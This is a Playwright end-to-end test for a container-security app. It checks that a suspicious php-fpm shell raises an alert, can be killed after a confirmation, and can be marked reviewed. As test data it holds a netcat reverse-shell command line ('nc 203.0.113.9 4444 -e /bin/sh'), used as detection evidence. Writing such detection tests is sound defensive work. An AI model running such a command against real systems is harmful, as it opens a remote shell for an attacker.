import { expect, type Page, test } from '@playwright/test';
import { type LaunchedApp, launchApp } from './app';
import { type DevHost, dotnetAvailable, startDevHost } from './devHost';
import { devPost, openSection, signIn } from './devTraffic';

/**
 * Suspicious processes (T038) against the DevHost: php-fpm in shop-web-1 starting a shell that
 * runs nc to an outside address raises the critical alert, its link opens Security's Processes
 * tab on that evidence with the frozen tree, Kill ends the shell after a confirmation, the
 * container's own Processes tab shows the rest, and Mark reviewed closes the evidence.
 */

test.skip(!dotnetAvailable(), 'needs the .NET SDK to build the server core DevHost');

let devHost: DevHost | undefined;
let launched: LaunchedApp | undefined;

test.beforeAll(async () => {
  test.setTimeout(300_000);
  devHost = await startDevHost();
});

test.afterAll(() => {
  devHost?.stop();
});

test.afterEach(async () => {
  await launched?.close();
  launched = undefined;
});

interface InboxEntry {
  title: string;
  route?: string;
}

function inbox(page: Page): Promise<InboxEntry[]> {
  return page.evaluate(() =>
    (
      window as unknown as { runova: { appNotifications: { list(): Promise<InboxEntry[]> } } }
    ).runova.appNotifications.list(),
  );
}

test('a web shell raises the alert, Kill ends it and Mark reviewed closes it', async () => {
  test.setTimeout(300_000);
  if (!devHost) throw new Error('The DevHost did not start');
  launched = await launchApp({
    settings: {},
    env: { RUNOVA_DEPLOY_DEV_CORE: String(devHost.port) },
  });
  const { page } = launched;
  await signIn(page);

  const planted = await devPost<{ found: number; shell: number; netcat: number }>(
    devHost.port,
    '/dev/processes/suspicious',
    { container: 'shop-web-1' },
  );
  expect(planted.found).toBeGreaterThan(0);

  // The alert reaches the inbox, and its link opens the Processes tab on that container.
  const title = /^Suspicious process in shop-web-1/;
  await expect
    .poll(async () => (await inbox(page)).find((entry) => title.test(entry.title))?.route, {
      timeout: 60_000,
    })
    .toContain('view=security&tab=processes&scope=process%3Ashop-web-1');
  const entry = (await inbox(page)).find((item) => title.test(item.title));
  await page.evaluate((route) => {
    window.location.hash = `#${route}`;
  }, entry?.route ?? '');
  await expect(page.getByRole('tab', { name: 'Processes', selected: true })).toBeVisible({
    timeout: 30_000,
  });

  // The evidence opens on its own, with the reasons and the frozen tree.
  const evidence = page.getByRole('list', { name: 'Suspicious processes' });
  await expect(evidence.getByText('php-fpm started a shell').first()).toBeVisible({
    timeout: 30_000,
  });
  const tree = page.getByRole('list', { name: 'The process tree when it was flagged' });
  await expect(tree.getByText("sh -c 'nc 203.0.113.9 4444 -e /bin/sh'")).toBeVisible({
    timeout: 30_000,
  });

  // Kill the shell, after a confirmation that says the site stays up.
  await tree.getByRole('button', { name: `Kill sh (PID ${planted.shell})` }).click();
  const confirm = page.getByRole('dialog', { name: `Kill sh (PID ${planted.shell})?` });
  await expect(confirm).toContainText('shop-web-1 and its main process keep running');
  await confirm.getByRole('button', { name: 'Kill process' }).click();
  await expect(page.getByText(`Killed sh (PID ${planted.shell}) in shop-web-1.`)).toBeVisible({
    timeout: 30_000,
  });
  await expect(evidence.getByText('Ended').first()).toBeVisible({ timeout: 30_000 });

  // The container's own Processes tab no longer has the shell, but still has nc under php-fpm.
  await openSection(page, 'Containers');
  await page
    .getByRole('list', { name: 'Containers' })
    .getByRole('button', { name: 'Open shop-web-1' })
    .click({ timeout: 30_000 });
  const drawer = page.getByRole('dialog', { name: 'shop-web-1' });
  await drawer.getByRole('tab', { name: 'Processes' }).click();
  const live = drawer.getByRole('list', { name: 'Processes', exact: true });
  await expect(live.locator(`[data-pid="${planted.netcat}"]`)).toBeVisible({ timeout: 30_000 });
  await expect(live.locator(`[data-pid="${planted.shell}"]`)).toHaveCount(0);
  await page.keyboard.press('Escape');

  // Mark reviewed closes the evidence and the alert.
  await openSection(page, 'Security');
  await page.getByRole('tab', { name: 'Processes' }).click();
  // The shell and the nc it started are both kept; one review closes them together.
  await page.getByRole('button', { name: /^Mark all \d+ reviewed$/ }).click();
  const review = page.getByRole('dialog', { name: /^Mark \d+ pieces of evidence as reviewed\?$/ });
  await review.getByRole('textbox').fill('Killed it and removed the upload.');
  await review.getByRole('button', { name: 'Mark reviewed' }).click();
  await expect(page.getByText(/Nothing suspicious waits for a look/)).toBeVisible({
    timeout: 30_000,
  });
});
